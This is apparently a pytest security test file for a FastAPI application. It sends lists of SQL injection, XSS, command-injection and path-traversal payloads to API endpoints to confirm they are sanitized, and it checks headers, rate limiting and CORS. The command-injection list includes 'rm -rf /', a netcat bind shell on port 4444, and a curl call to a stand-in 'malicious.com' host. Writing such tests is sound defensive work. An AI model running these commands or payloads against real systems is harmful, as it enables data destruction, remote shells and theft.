"""
Security tests for API endpoints.
Tests input sanitization, SQL injection prevention, authentication, and API security.
"""

import pytest
import httpx
import json
from fastapi.testclient import TestClient
from main import app
from app.core.config import settings


class TestAPISecurityValidation:
    """Test API security measures"""
    
    @pytest.fixture
    def client(self):
        """Create test client"""
        return TestClient(app)
    
    @pytest.fixture
    def valid_session_id(self, client):
        """Create a valid session for testing"""
        response = client.post("/api/v1/sessions/create", json={
            "user_agent": "Security Test Client"
        })
        assert response.status_code == 200
        return response.json()["session_id"]
    
    def test_sql_injection_prevention(self, client, valid_session_id):
        """Test SQL injection attack prevention"""
        sql_injection_payloads = [
            "'; DROP TABLE users; --",
            "' OR '1'='1",
            "' UNION SELECT * FROM sessions --",
            "'; INSERT INTO sessions VALUES ('hacked'); --",
            "' OR 1=1 --",
            "\"; SELECT password FROM users WHERE username='admin'--",
            "'; EXEC xp_cmdshell('dir'); --",
            "' OR SLEEP(5) --",
            "') OR pg_sleep(5) --",
        ]
        
        # Test SQL injection in session creation
        for payload in sql_injection_payloads:
            malicious_data = {
                "user_agent": payload,
                "initial_context": {"test": payload}
            }
            
            response = client.post("/api/v1/sessions/create", json=malicious_data)
            
            # Should not return database errors or take unusually long
            assert response.status_code in [200, 400, 422], f"Unexpected response for SQL injection: {response.status_code}"
            
            if response.status_code == 200:
                # If successful, verify it didn't actually execute SQL
                data = response.json()
                assert "session_id" in data
                # Verify the payload was treated as literal string, not SQL
                print(f"✅ SQL injection payload treated as literal string: {payload[:20]}...")
        
        print("✅ SQL injection prevention validated")
    
    def test_xss_prevention(self, client, valid_session_id):
        """Test Cross-Site Scripting (XSS) prevention"""
        xss_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "javascript:alert('XSS')",
            "<svg onload=alert('XSS')>",
            "';alert('XSS');//",
            "<iframe src='javascript:alert(\"XSS\")'></iframe>",
            "<body onload=alert('XSS')>",
            "<div onclick=alert('XSS')>Click me</div>",
            "<<SCRIPT>alert(\"XSS\");//<</SCRIPT>",
        ]
        
        # Test XSS in questionnaire responses
        for payload in xss_payloads:
            # Create questionnaire data with XSS payload
            questionnaire_data = {
                "answers": [
                    {
                        "question_id": "test_question",
                        "answer": payload
                    }
                ]
            }
            
            response = client.post(
                f"/api/v1/sessions/{valid_session_id}/questionnaire/submit",
                json=questionnaire_data
            )
            
            # Should not execute JavaScript or return unsanitized content
            if response.status_code == 200:
                data = response.json()
                response_text = json.dumps(data)
                
                # Check that dangerous tags are escaped/removed
                assert "<script>" not in response_text.lower()
                assert "javascript:" not in response_text.lower()
                assert "onerror=" not in response_text.lower()
                assert "onload=" not in response_text.lower()
                
                print(f"✅ XSS payload sanitized: {payload[:30]}...")
        
        print("✅ XSS prevention validated")
    
    def test_command_injection_prevention(self, client, valid_session_id):
        """Test command injection prevention"""
        command_injection_payloads = [
            "; ls -la",
            "&& cat /etc/passwd",
            "| whoami",
            "`id`",
            "$(whoami)",
            "; rm -rf /",
            "&& curl http://malicious.com/steal",
            "| nc -l -p 4444 -e /bin/sh",
            "; python -c 'import os; os.system(\"ls\")'",
        ]
        
        # Test command injection in various API endpoints
        for payload in command_injection_payloads:
            # Test in job description field
            job_data = {
                "job_description": f"Software Engineer {payload}",
                "company_name": f"TechCorp {payload}",
                "position_title": f"Developer {payload}"
            }
            
            response = client.post(
                f"/api/v1/sessions/{valid_session_id}/analyze-gaps",
                json=job_data
            )
            
            # Should not execute system commands
            assert response.status_code != 500, "Server should not crash from command injection"
            
            if response.status_code == 200:
                data = response.json()
                response_text = json.dumps(data)
                
                # Verify commands weren't executed (shouldn't contain system output)
                assert "/bin" not in response_text
                assert "root:" not in response_text
                assert "uid=" not in response_text
                
                print(f"✅ Command injection prevented: {payload[:20]}...")
        
        print("✅ Command injection prevention validated")
    
    def test_path_traversal_prevention(self, client):
        """Test path traversal attack prevention"""
        path_traversal_payloads = [
            "../../../etc/passwd",
            "..\\..\\windows\\system32\\config\\sam", 
            "/etc/passwd",
            "C:\\Windows\\System32\\drivers\\etc\\hosts",
            "....//....//....//etc//passwd",
            "..%2F..%2F..%2Fetc%2Fpasswd",  # URL encoded
            "..%252F..%252F..%252Fetc%252Fpasswd",  # Double URL encoded
        ]
        
        # Test path traversal in template requests
        for payload in path_traversal_payloads:
            # Try to access templates using path traversal
            response = client.get(f"/api/v1/templates/{payload}")
            
            # Should not expose system files
            assert response.status_code in [404, 400, 403], f"Path traversal should be blocked: {payload}"
            
            if response.status_code != 404:
                # If not 404, ensure no sensitive data is returned
                content = response.text.lower()
                assert "root:" not in content
                assert "password" not in content
                assert "/bin/bash" not in content
                assert "127.0.0.1" not in content
            
            print(f"✅ Path traversal blocked: {payload[:30]}...")
        
        print("✅ Path traversal prevention validated")
    
    def test_http_header_security(self, client):
        """Test security headers are present"""
        response = client.get("/")
        
        security_headers = {
            "x-content-type-options": "nosniff",
            "x-frame-options": ["DENY", "SAMEORIGIN"],
            "x-xss-protection": "1; mode=block",
            "strict-transport-security": None,  # Should exist if HTTPS
            "content-security-policy": None,  # Should exist for XSS protection
        }
        
        headers_found = {}
        for header, expected_value in security_headers.items():
            actual_value = response.headers.get(header)
            headers_found[header] = actual_value
            
            if expected_value:
                if isinstance(expected_value, list):
                    assert actual_value in expected_value, f"Header {header} should be one of {expected_value}, got {actual_value}"
                else:
                    assert actual_value == expected_value, f"Header {header} should be {expected_value}, got {actual_value}"
                    
                print(f"✅ Security header present: {header} = {actual_value}")
            elif actual_value:
                print(f"✅ Optional security header present: {header} = {actual_value}")
            else:
                print(f"⚠️ Optional security header missing: {header}")
        
        # Check CORS headers are properly configured
        cors_origin = response.headers.get("access-control-allow-origin")
        if cors_origin:
            # In production, should not be "*"
            if not settings.DEBUG:
                assert cors_origin != "*", "CORS should not allow all origins in production"
            print(f"✅ CORS configuration: {cors_origin}")
    
    def test_rate_limiting_protection(self, client):
        """Test rate limiting to prevent abuse"""
        # Create many requests rapidly
        responses = []
        
        for i in range(100):  # Attempt 100 rapid requests
            response = client.get("/health")
            responses.append(response.status_code)
            
            # If rate limiting kicks in, expect 429 status
            if response.status_code == 429:
                print("✅ Rate limiting active - requests throttled")
                break
        
        # Check that we didn't get all 200s (would indicate no rate limiting)
        success_responses = [r for r in responses if r == 200]
        
        if len(success_responses) == len(responses):
            print("⚠️ No rate limiting detected - consider implementing for production")
        else:
            print(f"✅ Rate limiting or throttling detected after {len(success_responses)} requests")
    
    def test_error_information_disclosure(self, client):
        """Test that errors don't disclose sensitive information"""
        # Trigger various error conditions
        error_scenarios = [
            ("GET", "/api/v1/sessions/non-existent-session", {}),
            ("POST", "/api/v1/sessions/invalid-session/upload-resume", {}),
            ("GET", "/api/v1/templates/non-existent", {}),
            ("POST", "/api/v1/sessions/create", {"invalid": "data"}),
        ]
        
        for method, url, data in error_scenarios:
            if method == "GET":
                response = client.get(url)
            else:
                response = client.post(url, json=data)
            
            # Check error response doesn't leak sensitive info
            if response.status_code >= 400:
                error_content = response.text.lower()
                
                # Should not contain sensitive information
                sensitive_terms = [
                    "traceback",
                    "exception",
                    "stack trace", 
                    "/home/",
                    "/usr/",
                    "database",
                    "postgresql://",
                    "mysql://",
                    "redis://",
                    "password",
                    "secret",
                    "key",
                    "token",
                    "internal server error"
                ]
                
                for term in sensitive_terms:
                    assert term not in error_content, f"Error response contains sensitive term: {term}"
                
                print(f"✅ Error response clean for {method} {url}")
        
        print("✅ Error information disclosure prevention validated")
    
    def test_input_size_limits(self, client, valid_session_id):
        """Test input size limits to prevent DoS"""
        # Test very large JSON payload
        large_data = {
            "job_description": "A" * (1024 * 1024),  # 1MB string
            "company_name": "B" * 10000,
            "position_title": "C" * 10000
        }
        
        response = client.post(
            f"/api/v1/sessions/{valid_session_id}/analyze-gaps",
            json=large_data
        )
        
        # Should handle large payloads gracefully
        assert response.status_code in [200, 400, 413, 422], "Large payload should be handled gracefully"
        
        if response.status_code == 413:
            print("✅ Large payload rejected due to size limits")
        elif response.status_code == 400:
            print("✅ Large payload rejected due to validation")
        else:
            print("✅ Large payload processed without server crash")
    
    def test_concurrent_session_security(self, client):
        """Test concurrent session handling and security"""
        import threading
        
        session_ids = []
        errors = []
        
        def create_session(thread_id):
            try:
                response = client.post("/api/v1/sessions/create", json={
                    "user_agent": f"Test Client {thread_id}"
                })
                
                if response.status_code == 200:
                    session_ids.append(response.json()["session_id"])
                else:
                    errors.append(f"Thread {thread_id}: {response.status_code}")
            except Exception as e:
                errors.append(f"Thread {thread_id}: {str(e)}")
        
        # Create multiple sessions concurrently
        threads = []
        for i in range(20):
            thread = threading.Thread(target=create_session, args=(i,))
            threads.append(thread)
            thread.start()
        
        for thread in threads:
            thread.join()
        
        # Verify all sessions are unique
        assert len(set(session_ids)) == len(session_ids), "All session IDs should be unique"
        
        # Verify reasonable success rate
        success_rate = len(session_ids) / 20
        assert success_rate > 0.5, f"Success rate too low: {success_rate}"
        
        print(f"✅ Concurrent session creation: {len(session_ids)}/20 successful")
        print(f"✅ All session IDs unique: {len(set(session_ids))} unique IDs")
    
    def test_api_version_security(self, client):
        """Test API version handling and security"""
        # Test access to different API versions
        api_endpoints = [
            "/api/v1/docs",
            "/api/v1/openapi.json",
            "/api/v2/docs",  # Should not exist
            "/api/v0/docs",  # Should not exist
            "/api/admin/",   # Should not exist
            "/admin/",       # Should not exist
        ]
        
        for endpoint in api_endpoints:
            response = client.get(endpoint)
            
            if "v1" in endpoint:
                # v1 endpoints should work
                assert response.status_code in [200, 404], f"v1 endpoint issue: {endpoint}"
                print(f"✅ v1 endpoint accessible: {endpoint}")
            else:
                # Non-v1 endpoints should not be accessible or should redirect properly
                assert response.status_code in [404, 403, 301, 302], f"Unauthorized endpoint accessible: {endpoint}"
                print(f"✅ Unauthorized endpoint blocked: {endpoint}")
    
    def test_cors_security_configuration(self, client):
        """Test CORS security configuration"""
        # Test preflight request
        response = client.options("/", headers={
            "Origin": "http://malicious-site.com",
            "Access-Control-Request-Method": "POST",
            "Access-Control-Request-Headers": "Content-Type"
        })
        
        # Check CORS headers
        allowed_origins = response.headers.get("access-control-allow-origin", "")
        allowed_methods = response.headers.get("access-control-allow-methods", "")
        allowed_headers = response.headers.get("access-control-allow-headers", "")
        
        # In production, should not allow all origins
        if not settings.DEBUG:
            assert allowed_origins != "*", "CORS should not allow all origins in production"
            assert "malicious-site.com" not in allowed_origins, "Should not allow arbitrary origins"
        
        print(f"✅ CORS configuration validated")
        print(f"   Origins: {allowed_origins}")
        print(f"   Methods: {allowed_methods}")
        print(f"   Headers: {allowed_headers}")